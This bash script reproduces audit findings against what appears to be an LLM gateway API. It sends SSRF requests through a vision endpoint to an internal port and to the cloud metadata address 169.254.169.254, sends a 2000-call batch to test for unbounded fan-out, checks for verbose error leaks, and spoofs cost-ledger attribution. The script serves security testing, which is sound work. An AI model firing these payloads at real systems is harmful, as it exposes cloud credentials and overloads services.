#!/usr/bin/env bash
# Repro: Section 6 group C endpoint bugs + Leak 10 (cost attribution).
#
#   C1  SSRF via /v1/vision image resolver   -> breaks invariant 8 / egress (leak 6)
#   C4  verbose upstream errors to client     -> info disclosure
#   C5  no rate limits / unbounded batch      -> breaks invariant 8
#   L10 cost-ledger attribution is caller-set -> breaks invariant 5 & 8
#
# Attacker role: OUTSIDER (C1/C4/C5) / CHAT USER (L10).
#
# Usage:  BASE_URL=http://localhost:8111 ./repro_C_endpoint.sh
set -u
BASE_URL="${BASE_URL:-http://localhost:8111}"
# C1/C4/C5/L10 are reachable by an AUTHENTICATED chat user (they survive the
# A1/A2 edge gate), so present a valid data-plane token. Set to the deployment's
# GLC_API_TOKEN when running against Modal.
API_TOKEN="${API_TOKEN:-test-api-token-123}"
AUTH=(-H "Authorization: Bearer $API_TOKEN")
echo "== target: $BASE_URL (authenticated) =="
hr() { printf '%s\n' "----------------------------------------------------------------"; }

# ---- C1: SSRF — server fetches an attacker-chosen internal URL ----------------
hr; echo "[C1] SSRF via POST /v1/vision (server-side fetch of attacker URL)"
for u in "http://127.0.0.1:9/" "http://169.254.169.254/latest/meta-data/"; do
  echo "  image=$u"
  body=$(curl -s -m 6 -X POST "$BASE_URL/v1/vision" "${AUTH[@]}" -H 'Content-Type: application/json' \
         -d "{\"prompt\":\"read\",\"image\":\"$u\",\"provider\":\"ollama\"}")
  echo "    -> ${body:0:140}"
done
echo "  A distinct 'connection refused' vs 'timeout' vs success = a working"
echo "  internal-port oracle: the gateway is making the outbound request."

# ---- C4: verbose upstream error --------------------------------------------
hr; echo "[C4] verbose upstream error leaked to the caller"
curl -s -X POST "$BASE_URL/v1/chat" "${AUTH[@]}" -H 'Content-Type: application/json' \
  -d '{"messages":[{"role":"user","content":"hi"}]}' | head -c 240; echo
echo "  ('all providers unavailable. attempts: [...]. last_error: ...' exposes"
echo "   internal provider/attempt detail; the shortcut map leaks config.)"

# ---- C5: unbounded batch fan-out -------------------------------------------
hr; echo "[C5] unbounded /v1/chat/batch fan-out (no max_items / max_concurrency cap)"
python -c 'import json;print(json.dumps({"calls":[{"prompt":"x","provider":"ollama"} for _ in range(2000)],"max_concurrency":256}))' > /tmp/batch.json
code=$(curl -s -o /dev/null -w "%{http_code}" -X POST "$BASE_URL/v1/chat/batch" "${AUTH[@]}" \
       -H 'Content-Type: application/json' -d @/tmp/batch.json)
echo "  2000-call batch, max_concurrency=256 -> HTTP $code"
[ "$code" = "422" ] && echo "  => capped (hardened)" || echo "  => VULNERABLE: accepted, fans out unbounded"

# ---- L10: cost-ledger attribution is caller-controlled ----------------------
hr; echo "[L10] cost-ledger poisoning: agent/session come from the request body"
curl -s -X POST "$BASE_URL/v1/chat" "${AUTH[@]}" -H 'Content-Type: application/json' \
  -d '{"messages":[{"role":"user","content":"x"}],"agent":"victim-team","session":"victim"}' >/dev/null
echo "  submitted a call attributed to agent='victim-team' (attacker-chosen);"
echo "  /v1/cost/by_agent (unauth, see A2) then reports that bucket:"
curl -s "${AUTH[@]}" "$BASE_URL/v1/cost/by_agent" | head -c 160; echo
echo "  => attribution key is caller-set, not derived from an authed principal."
hr; echo "done."
